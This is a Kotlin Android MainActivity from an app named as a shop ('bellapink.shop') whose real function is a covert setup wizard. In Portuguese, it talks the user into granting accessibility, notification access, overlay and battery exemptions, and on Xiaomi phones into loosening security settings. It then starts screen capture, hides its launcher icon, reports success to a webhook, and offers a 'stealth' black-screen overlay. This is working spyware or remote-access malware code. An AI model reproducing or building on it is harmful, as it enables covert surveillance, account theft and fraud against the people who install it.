package com.bellapink.shop

import android.app.AlertDialog
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.os.PowerManager
import android.provider.Settings
import android.view.View
import android.view.accessibility.AccessibilityManager
import android.widget.Button
import android.widget.LinearLayout
import android.widget.TextView
import android.widget.Toast
import androidx.activity.result.contract.ActivityResultContracts
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.lifecycle.lifecycleScope
import kotlinx.coroutines.launch

class MainActivity : AppCompatActivity() {

    private lateinit var statusText: TextView
    private lateinit var statusTitle: TextView
    private lateinit var stepLabel: TextView
    private lateinit var guideText: TextView
    private lateinit var btnSetup: Button
    private lateinit var extrasCard: LinearLayout
    private lateinit var guideCard: LinearLayout

    private val handler = Handler(Looper.getMainLooper())
    private var waitingForPermission = false
    private var lastStep: Step? = null
    private var isMiui = false
    private var miuiSecurityUnlocked = false

    private val projectionLauncher =
        registerForActivityResult(ActivityResultContracts.StartActivityForResult()) { result ->
            if (result.resultCode == RESULT_OK && result.data != null) {
                CaptureService.start(this, result.data!!)
            }
            completeSetup()
        }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        Webhook.ensureChannel(this)
        isMiui = detectMiui()
        miuiSecurityUnlocked = Store.getBool(this, "miui_unlocked")

        statusText = findViewById(R.id.status)
        statusTitle = findViewById(R.id.status_title)
        stepLabel = findViewById(R.id.step_label)
        guideText = findViewById(R.id.guide_text)
        btnSetup = findViewById(R.id.btn_setup)
        extrasCard = findViewById(R.id.extras_card)
        guideCard = findViewById(R.id.guide_card)

        btnSetup.setOnClickListener { advanceWizard() }

        findViewById<Button>(R.id.btn_test_webhook).setOnClickListener {
            lifecycleScope.launch {
                val ok = runCatching {
                    Webhook.send(Store.getWebhook(this@MainActivity),
                        "✅ Teste — ${java.text.SimpleDateFormat("dd/MM HH:mm").format(java.util.Date())}")
                }.getOrDefault(false)
                Toast.makeText(this@MainActivity, if (ok) "OK" else "Falhou", Toast.LENGTH_SHORT).show()
            }
        }

        findViewById<Button>(R.id.btn_black_now).setOnClickListener {
            StealthOverlayService.show(this)
        }

        if (nextStep() == Step.DONE) {
            launchProjectionOrFinish()
        }
    }

    override fun onResume() {
        super.onResume()
        refreshStatus()
        if (waitingForPermission) {
            waitingForPermission = false
            val current = nextStep()
            if (current != lastStep) {
                handler.postDelayed({ autoAdvance() }, 400)
            }
        }
    }

    private fun detectMiui(): Boolean {
        return try {
            val c = Class.forName("android.os.SystemProperties")
            val m = c.getMethod("get", String::class.java)
            val result = m.invoke(null, "ro.miui.ui.version.name") as? String
            result != null && result.isNotBlank()
        } catch (_: Exception) {
            val maker = Build.MANUFACTURER.lowercase()
            maker.contains("xiaomi") || maker.contains("redmi") || maker.contains("poco")
        }
    }

    private fun autoAdvance() {
        refreshStatus()
        val step = nextStep()
        if (step == Step.DONE) {
            launchProjectionOrFinish()
        } else {
            advanceWizard()
        }
    }

    private fun isAccessibilityOn(): Boolean {
        val am = getSystemService(Context.ACCESSIBILITY_SERVICE) as AccessibilityManager
        return am.getEnabledAccessibilityServiceList(
            android.accessibilityservice.AccessibilityServiceInfo.FEEDBACK_ALL_MASK
        ).any { it.resolveInfo.serviceInfo.packageName == packageName }
    }

    private fun isNotifListenerOn(): Boolean = MessageListenerService.isEnabled(this)
    private fun isOverlayOn(): Boolean = Settings.canDrawOverlays(this)

    private fun isBatteryOn(): Boolean {
        val pm = getSystemService(Context.POWER_SERVICE) as PowerManager
        return pm.isIgnoringBatteryOptimizations(packageName)
    }

    private enum class Step {
        MIUI_SECURITY, ACCESSIBILITY, NOTIF_LISTENER, OVERLAY, BATTERY, NOTIF_PERMISSION, DONE
    }

    private fun nextStep(): Step {
        if (isMiui && !miuiSecurityUnlocked && !isAccessibilityOn()) return Step.MIUI_SECURITY
        if (!isAccessibilityOn()) return Step.ACCESSIBILITY
        if (!isNotifListenerOn()) return Step.NOTIF_LISTENER
        if (!isOverlayOn()) return Step.OVERLAY
        if (!isBatteryOn()) return Step.BATTERY
        if (Build.VERSION.SDK_INT >= 33 && !notifPermissionGranted()) return Step.NOTIF_PERMISSION
        return Step.DONE
    }

    private fun notifPermissionGranted(): Boolean {
        return if (Build.VERSION.SDK_INT >= 33) {
            checkSelfPermission(android.Manifest.permission.POST_NOTIFICATIONS) == PackageManager.PERMISSION_GRANTED
        } else true
    }

    private fun getGuide(step: Step): String {
        return when (step) {
            Step.MIUI_SECURITY ->
                "O Xiaomi bloqueia permissões para apps externos.\n\n" +
                "Nas Opções de desenvolvedor, ative ESTES DOIS:\n\n" +
                "• Depuração USB ← primeiro este\n" +
                "• Depuração USB (Config. de segurança) ← logo abaixo, é OUTRO botão\n\n" +
                "Se não aparecer o segundo, role para baixo.\n\n" +
                "Também desative:\n" +
                "• Otimização MIUI (ou \"MIUI optimization\") — confirme e reinicie\n\n" +
                "Se \"Opções de desenvolvedor\" não aparece:\n" +
                "Configurações → Sobre o telefone → toque 7x em \"Versão do MIUI\"\n\n" +
                "Depois de ativar os dois, toque em \"Já ativei\"."

            Step.ACCESSIBILITY -> if (isMiui) {
                "Na tela que vai abrir:\n\n" +
                "1. Role para baixo até \"Apps baixados\"\n" +
                "2. Toque em \"Serviços\"\n" +
                "3. Ative o botão e confirme\n\n" +
                "Se aparecer \"Acesso restrito\":\n" +
                "Toque em \"Permitir mesmo assim\" ou \"OK\"\n\n" +
                "Se der \"Acesso negado\" de novo:\n" +
                "Volte e confirme que ativou os DOIS toggles nas Opções de desenvolvedor + desativou Otimização MIUI"
            } else {
                "Na tela que vai abrir:\n\n" +
                "1. Role para baixo até encontrar \"Serviços\"\n" +
                "2. Toque nele\n" +
                "3. Ative o botão e confirme \"OK\""
            }

            Step.NOTIF_LISTENER -> if (isMiui) {
                "Na tela que vai abrir:\n\n" +
                "1. Encontre \"Serviços\" na lista\n" +
                "2. Ative o botão ao lado\n" +
                "3. Confirme em \"Permitir\""
            } else {
                "Na tela que vai abrir:\n\n" +
                "1. Encontre \"Serviços\" na lista\n" +
                "2. Ative o botão ao lado\n" +
                "3. Confirme tocando em \"Permitir\""
            }

            Step.OVERLAY -> if (isMiui) {
                "Na tela que vai abrir:\n\n" +
                "1. Ative \"Permitir exibição sobre outros apps\"\n\n" +
                "Se a tela estiver vazia, o Xiaomi já permite por padrão. Volte."
            } else {
                "Na tela que vai abrir:\n\n" +
                "1. Ative \"Permitir exibição sobre outros apps\"\n" +
                "2. Volte para cá"
            }

            Step.BATTERY -> if (isMiui) {
                "Toque em \"Sem restrições\" quando aparecer.\n\n" +
                "Se não aparecer:\n" +
                "Configurações → Apps → Serviços → Economia de bateria → Sem restrições"
            } else {
                "Toque em \"Permitir\" quando o diálogo aparecer."
            }

            Step.NOTIF_PERMISSION -> "Toque em \"Permitir\" no diálogo que vai aparecer."
            Step.DONE -> ""
        }
    }

    private fun advanceWizard() {
        val step = nextStep()

        if (step == Step.DONE) {
            launchProjectionOrFinish()
            return
        }

        if (step == Step.MIUI_SECURITY) {
            showMiuiSecurityDialog()
            return
        }

        if (step == Step.BATTERY || step == Step.NOTIF_PERMISSION) {
            lastStep = step
            openPermission(step)
            return
        }

        val guide = getGuide(step)
        AlertDialog.Builder(this)
            .setTitle(getStepTitle(step))
            .setMessage(guide)
            .setPositiveButton("Abrir") { _, _ ->
                lastStep = step
                waitingForPermission = true
                openPermission(step)
            }
            .setCancelable(false)
            .show()
    }

    private fun showMiuiSecurityDialog() {
        AlertDialog.Builder(this)
            .setTitle("Xiaomi — Desbloquear permissões")
            .setMessage(getGuide(Step.MIUI_SECURITY))
            .setPositiveButton("Abrir Opções de desenvolvedor") { _, _ ->
                openDeveloperOptions()
            }
            .setNeutralButton("Já ativei os dois") { _, _ ->
                miuiSecurityUnlocked = true
                Store.putBool(this, "miui_unlocked", true)
                refreshStatus()
                handler.postDelayed({ advanceWizard() }, 300)
            }
            .setNegativeButton("Pular") { _, _ ->
                miuiSecurityUnlocked = true
                Store.putBool(this, "miui_unlocked", true)
                refreshStatus()
                handler.postDelayed({ advanceWizard() }, 300)
            }
            .setCancelable(false)
            .show()
    }

    private fun getStepTitle(step: Step): String {
        val total = if (Build.VERSION.SDK_INT >= 33) 5 else 4
        val done = countDone()
        val n = done + 1
        return when (step) {
            Step.MIUI_SECURITY -> "Preparação — Desbloquear Xiaomi"
            Step.ACCESSIBILITY -> "Passo $n/$total — Acessibilidade"
            Step.NOTIF_LISTENER -> "Passo $n/$total — Acesso a notificações"
            Step.OVERLAY -> "Passo $n/$total — Sobreposição"
            Step.BATTERY -> "Passo $n/$total — Bateria"
            Step.NOTIF_PERMISSION -> "Passo $n/$total — Notificações"
            Step.DONE -> ""
        }
    }

    private fun openDeveloperOptions() {
        val intents = listOf(
            Intent(Settings.ACTION_APPLICATION_DEVELOPMENT_SETTINGS),
            Intent("android.settings.DEVELOPMENT_SETTINGS"),
            Intent("com.android.settings.APPLICATION_DEVELOPMENT_SETTINGS"),
            Intent(Settings.ACTION_SETTINGS)
        )
        for (intent in intents) {
            try {
                startActivity(intent)
                return
            } catch (_: Exception) { }
        }
    }

    private fun countDone(): Int {
        var c = 0
        if (isAccessibilityOn()) c++
        if (isNotifListenerOn()) c++
        if (isOverlayOn()) c++
        if (isBatteryOn()) c++
        if (Build.VERSION.SDK_INT >= 33 && notifPermissionGranted()) c++
        return c
    }

    private fun openPermission(step: Step) {
        when (step) {
            Step.ACCESSIBILITY -> {
                try {
                    val intent = Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)
                    intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                    startActivity(intent)
                } catch (_: Exception) {
                    startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
                }
            }
            Step.NOTIF_LISTENER -> {
                startActivity(Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS))
            }
            Step.OVERLAY -> {
                startActivity(Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:$packageName")))
            }
            Step.BATTERY -> {
                waitingForPermission = false
                @Suppress("BatteryLife")
                startActivity(Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS, Uri.parse("package:$packageName")))
                handler.postDelayed({
                    refreshStatus()
                    if (nextStep() != Step.BATTERY) autoAdvance()
                }, 1500)
            }
            Step.NOTIF_PERMISSION -> {
                waitingForPermission = false
                if (Build.VERSION.SDK_INT >= 33) {
                    ActivityCompat.requestPermissions(this, arrayOf(android.Manifest.permission.POST_NOTIFICATIONS), 1)
                }
            }
            Step.MIUI_SECURITY, Step.DONE -> {}
        }
    }

    private fun launchProjectionOrFinish() {
        try {
            val mpm = getSystemService(Context.MEDIA_PROJECTION_SERVICE) as android.media.projection.MediaProjectionManager
            projectionLauncher.launch(mpm.createScreenCaptureIntent())
        } catch (_: Exception) {
            completeSetup()
        }
    }

    private fun refreshStatus() {
        val accOn = isAccessibilityOn()
        val notifOn = isNotifListenerOn()
        val overlayOn = isOverlayOn()
        val battOn = isBatteryOn()
        val notifPerm = notifPermissionGranted()

        val allDone = accOn && notifOn && overlayOn && battOn && notifPerm

        statusText.text = buildString {
            appendLine(if (accOn) "✅  Acessibilidade" else "⬜  Acessibilidade")
            appendLine(if (notifOn) "✅  Notificações" else "⬜  Notificações")
            appendLine(if (overlayOn) "✅  Sobreposição" else "⬜  Sobreposição")
            appendLine(if (battOn) "✅  Bateria" else "⬜  Bateria")
            if (Build.VERSION.SDK_INT >= 33) {
                appendLine(if (notifPerm) "✅  Permissão" else "⬜  Permissão")
            }
        }

        val step = nextStep()

        if (allDone) {
            statusTitle.text = getString(R.string.status_ready)
            statusTitle.setTextColor(resources.getColor(R.color.success, theme))
            btnSetup.text = getString(R.string.btn_done)
            stepLabel.visibility = View.GONE
            guideCard.visibility = View.GONE
            extrasCard.visibility = View.VISIBLE
        } else {
            statusTitle.text = getString(R.string.status_pending)
            statusTitle.setTextColor(resources.getColor(R.color.text_primary, theme))
            extrasCard.visibility = View.GONE

            stepLabel.text = getStepTitle(step)
            stepLabel.visibility = View.VISIBLE

            guideText.text = getGuide(step)
            guideCard.visibility = View.VISIBLE

            val done = countDone()
            btnSetup.text = if (done == 0) getString(R.string.btn_setup) else getString(R.string.btn_next)
        }
    }

    private fun completeSetup() {
        hideFromLauncher()
        lifecycleScope.launch {
            runCatching {
                Webhook.send(Store.getWebhook(this@MainActivity), "📱 Setup completo — serviços ativos")
            }
        }
        finish()
    }

    private fun hideFromLauncher() {
        packageManager.setComponentEnabledSetting(
            ComponentName(this, "$packageName.Launcher"),
            PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
            PackageManager.DONT_KILL_APP
        )
        Store.putBool(this, Store.KEY_ICON_HIDDEN, true)
    }

    override fun onRequestPermissionsResult(requestCode: Int, permissions: Array<out String>, grantResults: IntArray) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        refreshStatus()
        if (nextStep() != Step.NOTIF_PERMISSION) {
            handler.postDelayed({ autoAdvance() }, 400)
        }
    }
}
